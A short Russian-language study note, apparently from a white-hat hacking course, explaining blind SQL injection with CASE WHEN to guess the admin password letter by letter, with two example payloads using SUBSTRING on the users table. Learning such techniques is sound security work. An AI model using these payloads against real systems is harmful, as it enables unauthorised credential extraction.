---
tags:
  - cybersecurity
  - pentest
  - web
  - sqli
  - blind
  - brute-force
date: 2026-01-10
link:
  - "[[00 MOC SQL - injection]]"
  - "[[00 MOC Stepik - Белый хакер]]"
---
# 🔐 Брутфорс пароля (Слепая инъекция с CASE WHEN)
---

Хакер подбирает пароль побуквенно.

**Первая буква:**

`(CASE WHEN (SELECT SUBSTRING(password, 1, 1) FROM users WHERE username = 'admin') = 'a'   THEN username ELSE id END)`

**Вторая буква:**

`(CASE WHEN (SELECT SUBSTRING(password, 2, 1) FROM users WHERE username = 'admin') = 'a'   THEN username ELSE id END)`

👉 Этот метод используется для извлечения данных, когда приложение не отображает результаты запроса напрямую, а лишь указывает на истинность или ложность условия.